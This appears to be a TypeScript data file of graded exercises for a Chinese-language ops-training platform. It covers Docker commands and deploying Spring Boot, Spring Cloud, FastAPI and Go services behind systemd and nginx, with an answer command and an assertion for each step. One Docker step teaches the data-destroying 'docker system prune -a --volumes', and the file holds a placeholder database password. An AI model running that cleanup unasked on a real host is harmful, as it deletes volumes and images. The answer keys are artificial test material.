    { id: "net-bridge", title: "创建 bridge 网络", prompt: "创建一个 bridge 驱动的网络 mybridge（Docker 默认的容器网络模式）。", check: "终端回一个 mybridge", hint: "docker network create --driver bridge mybridge", command: "docker network create --driver bridge mybridge", action: "docker-network-create" },
    { id: "net-inspect2", title: "检查网络详情", prompt: "查看 mybridge 的详情：驱动是什么、上面挂了谁。", check: "JSON 里 Driver 是 bridge，Containers 里有 web", hint: "docker network inspect mybridge", command: "docker network inspect mybridge", action: "docker-network-inspect" },
    { id: "net-connect", title: "连接容器到网络", prompt: "把一个已经在运行的容器接进这个网络，让它能和网络里的其他容器通信。", check: "终端回一个 web；docker network inspect mybridge 的 Containers 里出现 web", hint: "docker network connect mybridge web", command: "docker network connect mybridge web", action: "docker-network-connect" },
  ]},
  { id: 19, title: "Docker 安全", subtitle: "非 root 运行、只读文件系统。", difficulty: 4, icon: "🔒", steps: [
    { id: "run-readonly", title: "只读容器", prompt: "以只读文件系统起容器：就算容器被攻破，也改不了里面的文件。", check: "终端回一行容器 ID；docker ps 里 readonly 在运行", hint: "docker run -d --name readonly --read-only nginx", command: "docker run -d --name readonly --read-only nginx", action: "docker-run" },
    { id: "run-user", title: "指定用户运行", prompt: "不用 root 跑容器，指定 UID/GID 1000:1000 运行。", check: "终端回一行容器 ID；docker ps 里 userapp 在运行，说明 1000 号用户也能把服务跑起来", hint: "docker run -d --name userapp --user 1000:1000 nginx", command: "docker run -d --name userapp --user 1000:1000 nginx", action: "docker-run" },
  ]},
  { id: 20, title: "Docker 日志驱动", subtitle: "配置容器日志输出方式。", difficulty: 3, icon: "📋", steps: [
    { id: "seed-web", title: "准备一个 web 容器", prompt: "要读 web 的日志，就得先有这个容器：后台启动 web。", check: "终端回一行容器 ID；docker ps 能看到 web", hint: "docker run -d --name web -p 8080:80 nginx", command: "docker run -d --name web -p 8080:80 nginx", action: "docker-run" },
    { id: "run-json", title: "JSON 日志驱动", prompt: "起容器时把日志驱动指定成 json-file。", check: "终端回一行容器 ID；docker ps 里 jsonlog 在运行", hint: "docker run -d --name jsonlog --log-driver json-file nginx", command: "docker run -d --name jsonlog --log-driver json-file nginx", action: "docker-run" },
    { id: "logs-tail", title: "查看最近日志", prompt: "只看 web 容器最后 5 行日志，别刷屏。", check: "三行日志，最后一行是 connection established", hint: "docker logs --tail 5 web", command: "docker logs --tail 5 web", action: "docker-logs" },
  ]},
  { id: 21, title: "Docker 事件监控", subtitle: "docker events 实时监控。", difficulty: 3, icon: "📡", steps: [
    { id: "events", title: "查看事件（模拟）", prompt: "看最近一小时的容器事件流水：谁被创建、启动、停止。", check: "五行事件，包含 container create / start / stop", hint: "docker events --since '1h'", command: "docker events --since '1h'", action: "docker-events" },
  ]},
  { id: 22, title: "Docker stats", subtitle: "实时监控容器资源使用。", difficulty: 3, icon: "📈", steps: [
    { id: "stats-all", title: "查看所有容器资源", prompt: "看所有运行中容器的资源占用（--no-stream 只取一次快照，不实时刷屏）。", check: "当前没有运行中的容器，所以只剩表头；先 docker run 起个容器再跑，就会多出数据行", hint: "docker stats --no-stream", command: "docker stats --no-stream", action: "docker-stats" },
  ]},
  { id: 23, title: "容器重启策略", subtitle: "always、unless-stopped、on-failure。", difficulty: 3, icon: "🔄", steps: [
    { id: "run-restart", title: "设置重启策略", prompt: "给容器设置重启策略 always：进程挂了 Docker 自动把它拉起来。", check: "终端回一行容器 ID；下一步 docker inspect 就能看到这个策略被记进了容器配置", hint: "docker run -d --name autorestart --restart always nginx", command: "docker run -d --name autorestart --restart always nginx", action: "docker-run" },
    { id: "inspect-restart", title: "查看重启配置", prompt: "验证重启策略真的写进容器配置了。", check: "JSON 里 HostConfig.RestartPolicy.Name 是 always", hint: "docker inspect autorestart", command: "docker inspect autorestart", action: "docker-inspect" },
  ]},
  { id: 24, title: "Dockerfile 常用指令", subtitle: "RUN / COPY / EXPOSE / CMD / ENTRYPOINT。", difficulty: 3, icon: "📄", steps: [
    { id: "build-custom", title: "自定义构建", prompt: "用自己写的 Dockerfile 构建 myapp:v1（RUN / COPY / EXPOSE / CMD 都写在里面）。", check: "终端出现 naming to docker.io/library/myapp:v1", hint: "docker build -t myapp:v1 .", command: "docker build -t myapp:v1 .", action: "docker-build" },
  ]},

  // ── Phase 4: 专家 (25-29) ──
  { id: 25, title: "Docker Swarm 概念", subtitle: "集群初始化和服务管理。", difficulty: 5, icon: "🐝", steps: [
    { id: "swarm-init", title: "初始化集群", prompt: "把当前节点初始化成 Swarm 集群的 manager。", check: "终端提示 Swarm initialized: current node is now a manager.", hint: "docker swarm init", command: "docker swarm init", action: "docker-swarm" },
    { id: "service-create", title: "创建服务", prompt: "在集群里创建一个服务 swarmweb，跑 3 个副本。", check: "终端提示 Service created", hint: "docker service create --name swarmweb --replicas 3 -p 8080:80 nginx", command: "docker service create --name swarmweb --replicas 3 -p 8080:80 nginx", action: "docker-service" },
    { id: "service-ls", title: "查看服务", prompt: "看集群里有哪些服务、副本起了几个。", check: "swarmweb 的 REPLICAS 是 3/3", hint: "docker service ls", command: "docker service ls", action: "docker-service" },
  ]},
  { id: 26, title: "Docker Stack", subtitle: "docker stack deploy 部署完整应用栈。", difficulty: 5, icon: "📚", steps: [
    { id: "stack-deploy", title: "部署栈", prompt: "用 docker-compose.yml 部署一个完整应用栈 mystack。", check: "终端出现 Creating network…… / Creating service…… / Stack deployed", hint: "docker stack deploy -c docker-compose.yml mystack", command: "docker stack deploy -c docker-compose.yml mystack", action: "docker-stack" },
    { id: "stack-ls", title: "查看栈", prompt: "看当前有哪些栈。", check: "mystack 一行，SERVICES 是 3，ORCHESTRATION 是 Swarm", hint: "docker stack ls", command: "docker stack ls", action: "docker-stack" },
  ]},
  { id: 27, title: "Docker 卷高级", subtitle: "卷驱动和 NFS 挂载。", difficulty: 4, icon: "💾", steps: [
    { id: "vol-driver", title: "指定卷驱动", prompt: "创建数据卷时指定驱动和参数（这里用 local 驱动 + NFS 类型）。", check: "终端回一个 nfsvol", hint: "docker volume create --driver local --opt type=nfs nfsvol", command: "docker volume create --driver local --opt type=nfs nfsvol", action: "docker-volume" },
    { id: "vol-inspect", title: "查看卷详情", prompt: "看这个卷的详情：驱动是什么、挂载点在宿主机哪个目录。", check: "JSON 里 Mountpoint 是 /var/lib/docker/volumes/nfsvol/_data", hint: "docker volume inspect nfsvol", command: "docker volume inspect nfsvol", action: "docker-volume-inspect" },
  ]},
  { id: 28, title: "Docker 网络别名", subtitle: "容器通过别名互相发现。", difficulty: 4, icon: "🔗", steps: [
    { id: "run-alias", title: "带别名启动", prompt: "在 appnet 网络里起一个容器 db1，并给它网络别名 database —— 其他容器就能用这个名字找到它。", check: "终端回一行容器 ID；docker ps 里 db1 在运行", hint: "docker run -d --name db1 --network appnet --network-alias database nginx", command: "docker run -d --name db1 --network appnet --network-alias database nginx", action: "docker-run" },
  ]},
  { id: 29, title: "Docker 系统清理", subtitle: "全面清理 Docker 资源。", difficulty: 3, icon: "🧹", steps: [
    { id: "system-prune-all", title: "全面清理", prompt: "大扫除：-a 连没用的镜像一起清，--volumes 连数据卷一起清。", check: "终端回一行 Total reclaimed space: 0B；docker ps -a 里一个容器都没有（本关从干净环境开始）", hint: "docker system prune -a --volumes", command: "docker system prune -a --volumes", action: "docker-prune" },
  ]},

  // ── Phase 5: 终极考核 (30) ──
  { id: 30, title: "终极 Docker 部署", subtitle: "🐳 完整微服务部署：构建 → 网络 → 数据卷 → 多容器 → 验证！", difficulty: 5, icon: "🚒", steps: [
    { id: "boss-build", title: "🚨 构建生产镜像", prompt: "第一步：构建生产镜像 myapp:2.0。", check: "终端出现 naming to docker.io/library/myapp:2.0", hint: "docker build -t myapp:2.0 .", command: "docker build -t myapp:2.0 .", action: "docker-build" },
    { id: "boss-net", title: "🚨 创建生产网络", prompt: "第二步：创建生产网络 prodnet。", check: "终端回一个 prodnet", hint: "docker network create prodnet", command: "docker network create prodnet", action: "docker-network-create" },
    { id: "boss-vol", title: "🚨 创建数据卷", prompt: "第三步：创建数据卷 proddata（数据库的数据不能丢）。", check: "终端回一个 proddata", hint: "docker volume create proddata", command: "docker volume create proddata", action: "docker-volume" },
    { id: "boss-db", title: "🚨 启动数据库容器", prompt: "第四步：启动数据库容器 db：接进前一步建好的 prodnet 网络，并挂上前一步建好的 proddata 数据卷。", check: "终端回一行容器 ID；docker inspect db 的 Mounts 里是 proddata，Networks 里是 prodnet", hint: "docker run -d --name db --network prodnet -v proddata:/var/lib/data nginx", command: "docker run -d --name db --network prodnet -v proddata:/var/lib/data nginx", action: "docker-run" },
    { id: "boss-app", title: "🟡 启动应用容器", prompt: "第五步：用 myapp:2.0 起应用容器 app，接进 prodnet 并映射 8080。", check: "终端回一行容器 ID；docker inspect app 里能看到网络 prodnet 和端口映射", hint: "docker run -d --name app --network prodnet -p 8080:80 myapp:2.0", command: "docker run -d --name app --network prodnet -p 8080:80 myapp:2.0", action: "docker-run-demo" },
    { id: "boss-verify", title: "🟡 验证部署", prompt: "第六步：确认两个容器都在跑。", check: "表里两行：db 和 app，STATUS 都是 Up", hint: "docker ps", command: "docker ps", action: "docker-ps" },
    { id: "boss-logs", title: "🟢 检查日志", prompt: "第七步：看应用容器日志，确认服务正常。", check: "三行日志，包含 server listening on port 80", hint: "docker logs app", command: "docker logs app", action: "docker-logs" },
    { id: "boss-stats", title: "🟢 查看资源使用", prompt: "最后：看这两个容器的资源占用。", check: "表里两行：db 和 app，各带 CPU % 和 MEM USAGE", hint: "docker stats --no-stream", command: "docker stats --no-stream", action: "docker-stats" },
  ]},
];

// ─── Exports ─────────────────────────────────────────────────

/* ─── 部署实战：9 关（一关一个技术栈 + 一关现场排查） ─────────────
   判题原则和 linux 完全一致：挂了 outcome 的步骤只看结果，不看命令怎么敲出来的。
   有一条额外的规矩必须守住 ——「确认现场」这类步骤**不挂 outcome**：
   现场会被后面的操作改掉（改完配置再回头看 ss，端口表就变了），
   挂了断言以后一步都判不过，学生永远收不了关。这种步骤只判「你确实执行了这条诊断命令」，
   该看出什么写在 check 里，学生得自己读输出。 */
const deployLevels: ChallengeLevel[] = [
  // ── 1. Spring Boot 单体 ──
  { id: 1, title: "Spring Boot 单体：从 jar 到 systemd", subtitle: "第一个上线的服务。Java 单体应用的发布就三步：打产物、写启动单元、挂到 nginx 后面。这一关走完，任何单体服务你都会发。", difficulty: 3, icon: "▣", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "要发布的代码在 /srv/ops-api（/srv 是运维放服务代码的地方）。进到项目根目录 —— mvn 必须在 pom.xml 旁边跑。", check: "命令静默；pwd 显示 /srv/ops-api", hint: "cd /srv/ops-api", command: "cd /srv/ops-api", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-api" } },
    { id: "build", title: "打出可执行的 jar", prompt: "Spring Boot 打成 fat jar（内置 Tomcat，java -jar 就能跑）。发布机上不跑单元测试，直接跳过。", check: "终端出现 [INFO] BUILD SUCCESS，且 target/ 下生成了 ops-api-1.0.0.jar", hint: "mvn clean package -DskipTests", command: "mvn clean package -DskipTests", action: "build", outcome: { kind: "file", path: "/srv/ops-api/target/ops-api-1.0.0.jar" } },
    { id: "unit", title: "把启动方式写成 systemd 单元", prompt: "机器上没人开着终端守进程，得让 systemd 管它。用 sudo vim 新建 /etc/systemd/system/ops-api.service，按 i 进插入模式，把右边这段敲进去，Esc 后 :wq 保存。", check: "文件里出现 WorkingDirectory=/srv/ops-api 和 ExecStart=/usr/bin/java -jar target/ops-api-1.0.0.jar", hint: "sudo vim /etc/systemd/system/ops-api.service", command: "sudo vim /etc/systemd/system/ops-api.service", action: "vim", vimAppend: [
      "[Unit]",
      "Description=Ops API (Spring Boot)",
      "After=network.target",
      "",
      "[Service]",
      "Type=simple",
      "User=deploy",
      "WorkingDirectory=/srv/ops-api",
      "ExecStart=/usr/bin/java -jar target/ops-api-1.0.0.jar",
      "Restart=on-failure",
      "",
      "[Install]",
      "WantedBy=multi-user.target",
    ].join("\n"), outcome: { kind: "file", path: "/etc/systemd/system/ops-api.service", contains: "ExecStart=/usr/bin/java -jar target/ops-api-1.0.0.jar" } },
    { id: "reload", title: "让 systemd 重新认识单元", prompt: "写完 unit 文件，systemd 还不知道它 —— 必须先 daemon-reload 重新扫一遍 /etc/systemd/system/，否则 start 会报 Unit not found。", check: "命令静默（真机 daemon-reload 成功时一个字都不打）", hint: "sudo systemctl daemon-reload", command: "sudo systemctl daemon-reload", action: "systemctl" },
    { id: "enable", title: "设开机自启并立刻启动", prompt: "enable 管「开机/重启后还会起来」，--now 顺手把它现在就起起来 —— 生产上这两件事必须一起做，不然重启一次事故就来一次。", check: "命令静默；ss -lntp 里 8080 上出现 java", hint: "sudo systemctl enable --now ops-api", command: "sudo systemctl enable --now ops-api", action: "systemctl", outcome: { kind: "listener", port: 8080 } },
    { id: "health", title: "直接打应用端口做健康检查", prompt: "服务到底起没起、业务有没有就绪，不看进程表看健康端点（Spring Boot Actuator 给的 /actuator/health）。先绕过 nginx 直连 8080。", check: '回一行 {"status":"UP"}', hint: "curl -s localhost:8080/actuator/health", command: "curl -s localhost:8080/actuator/health", action: "curl", outcome: { kind: "output", contains: '"status":"UP"' } },
    { id: "nginx-conf", title: "把它挂到 nginx 后面", prompt: "外部只认 80 端口，应用躲在 127.0.0.1:8080 上不对外。用 sudo vim 新建 /etc/nginx/conf.d/ops-api.conf，把右边的 server 块敲进去。", check: "文件里出现 proxy_pass http://127.0.0.1:8080;", hint: "sudo vim /etc/nginx/conf.d/ops-api.conf", command: "sudo vim /etc/nginx/conf.d/ops-api.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name api.ops-lab.local;",
      "",
      "    location / {",
      "        proxy_pass http://127.0.0.1:8080;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "file", path: "/etc/nginx/conf.d/ops-api.conf", contains: "proxy_pass http://127.0.0.1:8080;" } },
    { id: "nginx-t", title: "起 nginx 之前先验配置", prompt: "nginx 是线上入口，配置写错就不能 reload/start —— 改动之后永远先 -t 校验一遍，再决定动不动线上。", check: "终端出现 nginx: configuration file /etc/nginx/nginx.conf test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx，走完整链路验一遍", prompt: "nginx 起来之后，从 80 端口打健康检查 —— 这一次请求真的经过了 nginx → 127.0.0.1:8080 → 应用，返回 200 才算上线成功。", check: '走 80 端口访问 /actuator/health 拿到 200 和 {"status":"UP"}', hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "http", port: 80, path: "/actuator/health", status: 200 } },
  ]},

  // ── 2. Spring Cloud 微服务 ──
  { id: 2, title: "Spring Cloud：一个入口，三个进程", subtitle: "微服务不是一个进程，是一堆进程。这次要一次上线注册中心 + 两个业务服务，nginx 按路径把它们分出去 —— 少起一个，那条路径就是 502。", difficulty: 4, icon: "⧉", steps: [
    { id: "cd", title: "站到父工程目录里", prompt: "微服务的代码在 /srv/ops-cloud：一个父 POM 带三个模块（registry / orders / users）。进到父工程根目录 —— reactor 构建是从这里发起的。", check: "命令静默；pwd 显示 /srv/ops-cloud", hint: "cd /srv/ops-cloud", command: "cd /srv/ops-cloud", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-cloud" } },
    { id: "build", title: "一次把三个模块都打出来", prompt: "父 POM 是 packaging=pom（自己不打 jar），mvn 会按 <modules> 顺序把每个子模块打一遍，产物在各自的 target/ 下。", check: "Reactor Summary 里三个模块都 SUCCESS，三个 jar 都生成", hint: "mvn clean package -DskipTests", command: "mvn clean package -DskipTests", action: "build", outcome: { kind: "all", of: [
      { kind: "file", path: "/srv/ops-cloud/registry/target/registry-1.0.0.jar" },
      { kind: "file", path: "/srv/ops-cloud/orders/target/orders-1.0.0.jar" },
      { kind: "file", path: "/srv/ops-cloud/users/target/users-1.0.0.jar" },
    ] } },
    { id: "reload", title: "让 systemd 认这三个单元", prompt: "三份 unit 文件是上一班值班写好的、机器还没 reload 过 —— 现在 systemd 一个都不认识。", check: "命令静默；systemctl list-units 里能看到三个服务", hint: "sudo systemctl daemon-reload", command: "sudo systemctl daemon-reload", action: "systemctl" },
    { id: "start-registry", title: "先起注册中心（8761）", prompt: "注册中心是所有服务的第一步：其他服务启动时要来它这儿登记。顺序反了，服务会起在一半。", check: "命令静默；ss -lntp 里 8761 上有 java 在听", hint: "sudo systemctl start ops-registry", command: "sudo systemctl start ops-registry", action: "systemctl", outcome: { kind: "listener", port: 8761 } },
    { id: "start-orders", title: "起订单服务（8081）", prompt: "业务服务之一：订单服务，内部端口 8081。它不走 80，外面访问不到 —— 这就是为什么后面要 nginx 分流。", check: "命令静默；ss -lntp 里 8081 上有 java 在听", hint: "sudo systemctl start ops-orders", command: "sudo systemctl start ops-orders", action: "systemctl", outcome: { kind: "listener", port: 8081 } },
    { id: "nginx-conf", title: "让 nginx 按路径分流", prompt: "两个服务都躲在内部端口上，nginx 负责把 /api/orders 和 /api/users 分别送下去。用 sudo vim 新建 /etc/nginx/conf.d/ops-cloud.conf，按右边这段敲（一个 server 里两条 location）。", check: "文件里同时出现 proxy_pass http://127.0.0.1:8081; 和 proxy_pass http://127.0.0.1:8082;", hint: "sudo vim /etc/nginx/conf.d/ops-cloud.conf", command: "sudo vim /etc/nginx/conf.d/ops-cloud.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    location /api/orders {",
      "        proxy_pass http://127.0.0.1:8081;",
      "    }",
      "",
      "    location /api/users {",
      "        proxy_pass http://127.0.0.1:8082;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/nginx/conf.d/ops-cloud.conf", contains: "proxy_pass http://127.0.0.1:8081;" },
      { kind: "file", path: "/etc/nginx/conf.d/ops-cloud.conf", contains: "proxy_pass http://127.0.0.1:8082;" },
    ] } },
    { id: "nginx-t", title: "校验配置", prompt: "两条 location、两个上游，写错了 nginx 直接不干活。改完先 -t。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx：订单那条路径先通", prompt: "nginx 起来以后，先验已经起好的订单服务 —— 80 端口的 /api/orders 应该 200。用户服务还没起，别急着看 /api/users。", check: "走 80 端口访问 /api/orders 返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "http", port: 80, path: "/api/orders", status: 200 } },
    { id: "start-users", title: "补上用户服务，再看那条路径", prompt: "用户服务还没起 —— 这条路径现在应该是 502（nginx 连着，上游没人听）。把它起起来，同一个入口再打一次。", check: "80 端口的 /api/users 从 502 变成 200", hint: "sudo systemctl start ops-users", command: "sudo systemctl start ops-users", action: "systemctl", outcome: { kind: "http", port: 80, path: "/api/users", status: 200 } },
    { id: "verify", title: "看端口表收尾", prompt: "一个入口 + 三个进程，全都在这台机器上。看一遍端口表，确认四个监听都在：80（nginx）、8761（注册中心）、8081、8082。", check: "ss -lntp 里 80 / 8761 / 8081 / 8082 四个端口都在听", hint: "ss -lntp", command: "ss -lntp", action: "ss", outcome: { kind: "output", contains: [":80", ":8761", ":8081", ":8082"] } },
  ]},

  // ── 3. FastAPI ──
  { id: 3, title: "FastAPI：虚拟环境 + 环境文件", subtitle: "Python 服务上线最容易踩的两个坑：依赖没装进虚拟环境、systemd 里漏了 EnvironmentFile。这台机器昨晚就崩在这两处，日志还留着。", difficulty: 4, icon: "◈", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "聊天服务在 /srv/ops-chat。先站到项目根目录 —— 后面装依赖、看配置都在这儿。", check: "命令静默；pwd 显示 /srv/ops-chat", hint: "cd /srv/ops-chat", command: "cd /srv/ops-chat", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-chat" } },
    { id: "journal", title: "先看昨晚它是怎么崩的", prompt: "服务现在处于 failed 状态。systemd 的日志里写着上一次启动的尸体：先读日志，再动手 —— 这是排障唯一的正确入口。", check: "能看到 Failed at step EXEC spawning .../.venv/bin/uvicorn: No such file or directory", hint: "sudo journalctl -u ops-chat -n 40", command: "sudo journalctl -u ops-chat -n 40", action: "journalctl", outcome: { kind: "output", contains: [".venv/bin/uvicorn", "No such file or directory"] } },
    { id: "venv-ls", title: "确认虚拟环境里有什么", prompt: "日志说 uvicorn 这个可执行文件不存在。看一眼虚拟环境的 bin 目录：解释器和 pip 都在（venv 建过了），但依赖一个都没装 —— 所以 bin 里没有 uvicorn。", check: "能看到 pip / python，但看不到 uvicorn", hint: "ls -l .venv/bin", command: "ls -l .venv/bin", action: "ls", outcome: { kind: "output", contains: ["pip", "python"] } },
    { id: "pip", title: "把依赖装进虚拟环境", prompt: "用虚拟环境里的 pip 装 requirements.txt —— 系统 pip 装的包装不进这个 venv，unit 里找的还是 .venv/bin/。装完之后 uvicorn 这个命令才会真的出现在 .venv/bin 里。", check: ".venv/bin 下出现 uvicorn，site-packages 里出现 uvicorn 目录", hint: ".venv/bin/pip install -r requirements.txt", command: ".venv/bin/pip install -r requirements.txt", action: "pip-install", outcome: { kind: "all", of: [
      { kind: "file", path: "/srv/ops-chat/.venv/bin/uvicorn" },
      { kind: "dir", path: "/srv/ops-chat/.venv/lib/python3.11/site-packages/uvicorn" },
    ] } },
    { id: "read-unit", title: "读启动单元，看它要什么环境变量", prompt: "unit 里写着这个服务从哪儿读运行时配置（EnvironmentFile 指向的文件），以及启动命令长什么样。这两行是 Python 服务上线的关键。", check: "能看到 EnvironmentFile=/etc/default/ops-chat 和 ExecStart=.../.venv/bin/uvicorn app.main:app ...", hint: "cat /etc/systemd/system/ops-chat.service", command: "cat /etc/systemd/system/ops-chat.service", action: "cat", outcome: { kind: "output", contains: ["EnvironmentFile=/etc/default/ops-chat", ".venv/bin/uvicorn"] } },
    { id: "read-config", title: "看代码到底要哪个变量", prompt: "应用自己的配置类 app/config.py 里写着哪些环境变量是必填的 —— 缺一个，启动时 pydantic 直接抛 ValidationError。", check: "能看到 Settings 里 DATABASE_URL 是必填（没有默认值）", hint: "cat app/config.py", command: "cat app/config.py", action: "cat", outcome: { kind: "output", contains: "DATABASE_URL" } },
    { id: "read-envfile", title: "对比环境文件里有什么", prompt: "再看 systemd 要读的那个环境文件：PORT 和 REDIS_URL 都在，唯独缺了 DATABASE_URL —— 这就是「依赖装好之后还会再崩一次」的原因。", check: "文件里有 PORT / REDIS_URL，没有 DATABASE_URL", hint: "cat /etc/default/ops-chat", command: "cat /etc/default/ops-chat", action: "cat", outcome: { kind: "output", contains: ["PORT=8000", "REDIS_URL"], notContains: "DATABASE_URL" } },
    { id: "fix-env", title: "把缺的变量补进去", prompt: "用 sudo vim 打开 /etc/default/ops-chat，把 DATABASE_URL 这一行补在末尾（按 i 进插入模式，Esc 后 :wq 保存）。", check: "文件里出现 DATABASE_URL=postgresql://ops:secret@127.0.0.1:5432/ops_chat", hint: "sudo vim /etc/default/ops-chat", command: "sudo vim /etc/default/ops-chat", action: "vim", vimAppend: "DATABASE_URL=postgresql://ops:secret@127.0.0.1:5432/ops_chat", outcome: { kind: "file", path: "/etc/default/ops-chat", contains: "DATABASE_URL=postgresql://ops:secret@127.0.0.1:5432/ops_chat" } },
    { id: "reload", title: "让 systemd 重新读环境文件", prompt: "改了 unit 相关的东西（这里改的是它 EnvironmentFile 指向的文件）之后，先 daemon-reload 再启动，否则拿的还是旧状态。", check: "命令静默", hint: "sudo systemctl daemon-reload", command: "sudo systemctl daemon-reload", action: "systemctl" },
    { id: "start", title: "启动服务", prompt: "依赖装齐了、环境变量补全了，现在让它起来。起来之后 uvicorn 会听在 8000 上。", check: "命令静默；ss -lntp 里 8000 上有 uvicorn 在听", hint: "sudo systemctl enable --now ops-chat", command: "sudo systemctl enable --now ops-chat", action: "systemctl", outcome: { kind: "listener", port: 8000 } },
    { id: "nginx-conf", title: "挂到 nginx 后面", prompt: "外部从 80 进来，转发给 8000 上的 uvicorn。用 sudo vim 新建 /etc/nginx/conf.d/ops-chat.conf。", check: "文件里出现 proxy_pass http://127.0.0.1:8000;", hint: "sudo vim /etc/nginx/conf.d/ops-chat.conf", command: "sudo vim /etc/nginx/conf.d/ops-chat.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    location / {",
      "        proxy_pass http://127.0.0.1:8000;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "file", path: "/etc/nginx/conf.d/ops-chat.conf", contains: "proxy_pass http://127.0.0.1:8000;" } },
    { id: "nginx-t", title: "校验配置", prompt: "老规矩：动线上之前先 -t。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx，走完整链路", prompt: "从 80 端口打健康检查 —— 这一次请求经过 nginx → 8000 的 uvicorn。返回 200 才算上线成功。", check: "走 80 端口访问 /healthz 返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "http", port: 80, path: "/healthz", status: 200 } },
  ]},

  // ── 4. Go 服务 ──
  { id: 4, title: "Go 服务：静态二进制 + 端口被占", subtitle: "Go 服务上线最干脆：编译出一个二进制直接跑。但这次 8080 上还躺着一个去年手工 nohup 起的老进程 —— 不把它请走，你的服务一步都起不来。", difficulty: 4, icon: "◆", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "指标采集服务在 /srv/ops-metrics。进到项目根目录（go.mod 在这儿）。", check: "命令静默；pwd 显示 /srv/ops-metrics", hint: "cd /srv/ops-metrics", command: "cd /srv/ops-metrics", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-metrics" } },
    { id: "ss", title: "先看端口占用情况", prompt: "单元里配的是 8080。动手之前先看端口表 —— 8080 上已经有人在听了，而且不是 systemd 管的东西。（这一步只看，不挂判定：现场会被后面的操作改掉）", check: "ss -lntp 里 8080 上有 ops-metrics 在听，进程号不是 systemd 起的那个", hint: "ss -lntp", command: "ss -lntp", action: "ss" },
    { id: "ps", title: "把占坑的进程找出来", prompt: "端口表只给了进程名，看进程详情要 ps。用管道把 ops-metrics 那一行捞出来，记下它的 PID。", check: "输出里有那个老进程的 PID 和启动命令", hint: "ps aux | grep ops-metrics", command: "ps aux | grep ops-metrics", action: "ps", outcome: { kind: "output", contains: "ops-metrics" } },
    { id: "kill", title: "把老进程请走", prompt: "确认过是没人要的老版本之后，按 PID 结束它。端口释放了，新服务才起得来。", check: "命令静默；再跑 ss -lntp，8080 上已经没人了", hint: "kill 3311（用上一步看到的 PID，这里示例就是 3311）", command: "kill 3311", action: "kill", outcome: { kind: "port-free", port: 8080 } },
    { id: "build", title: "编译出静态二进制", prompt: "Go 项目不需要运行时环境，一次编译出一个二进制。放 bin/ 下面，unit 里就写这个路径。", check: "命令静默（go build 成功时不打一个字）；bin/ops-metrics 出现且可执行", hint: "go build -o bin/ops-metrics ./cmd/api", command: "go build -o bin/ops-metrics ./cmd/api", action: "build", outcome: { kind: "file", path: "/srv/ops-metrics/bin/ops-metrics" } },
    { id: "unit", title: "写启动单元", prompt: "用 sudo vim 新建 /etc/systemd/system/ops-metrics.service：WorkingDirectory 指到项目目录，ExecStart 指到刚编译出来的二进制，端口通过 Environment 传进去（代码里读的是 $PORT）。", check: "文件里有 Environment=PORT=8080 和 ExecStart=/srv/ops-metrics/bin/ops-metrics", hint: "sudo vim /etc/systemd/system/ops-metrics.service", command: "sudo vim /etc/systemd/system/ops-metrics.service", action: "vim", vimAppend: [
      "[Unit]",
      "Description=Ops Metrics (Go)",
      "After=network.target",
      "",
      "[Service]",
      "Type=simple",
      "User=deploy",
      "WorkingDirectory=/srv/ops-metrics",
      "Environment=PORT=8080",
      "ExecStart=/srv/ops-metrics/bin/ops-metrics",
      "Restart=on-failure",
      "",
      "[Install]",
      "WantedBy=multi-user.target",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/systemd/system/ops-metrics.service", contains: "Environment=PORT=8080" },
      { kind: "file", path: "/etc/systemd/system/ops-metrics.service", contains: "ExecStart=/srv/ops-metrics/bin/ops-metrics" },
    ] } },
    { id: "reload", title: "让 systemd 认识新单元", prompt: "新写的 unit 文件 systemd 还没扫到，先 daemon-reload。", check: "命令静默", hint: "sudo systemctl daemon-reload", command: "sudo systemctl daemon-reload", action: "systemctl" },
    { id: "start", title: "启动服务", prompt: "端口空出来了、二进制在、单元也认了 —— 起吧。这一次它真的会听在 8080 上。", check: "命令静默；ss -lntp 里 8080 上出现 ops-metrics", hint: "sudo systemctl enable --now ops-metrics", command: "sudo systemctl enable --now ops-metrics", action: "systemctl", outcome: { kind: "listener", port: 8080 } },
    { id: "health", title: "直连端口做健康检查", prompt: "先绕过 nginx，直接打应用自己的 /healthz。", check: '回一行 {"status":"ok"}', hint: "curl -s localhost:8080/healthz", command: "curl -s localhost:8080/healthz", action: "curl", outcome: { kind: "output", contains: '"status":"ok"' } },
    { id: "nginx-conf", title: "挂到 nginx 后面", prompt: "用 sudo vim 新建 /etc/nginx/conf.d/ops-metrics.conf，把 80 的请求转给 8080。", check: "文件里出现 proxy_pass http://127.0.0.1:8080;", hint: "sudo vim /etc/nginx/conf.d/ops-metrics.conf", command: "sudo vim /etc/nginx/conf.d/ops-metrics.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    location / {",
      "        proxy_pass http://127.0.0.1:8080;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "file", path: "/etc/nginx/conf.d/ops-metrics.conf", contains: "proxy_pass http://127.0.0.1:8080;" } },
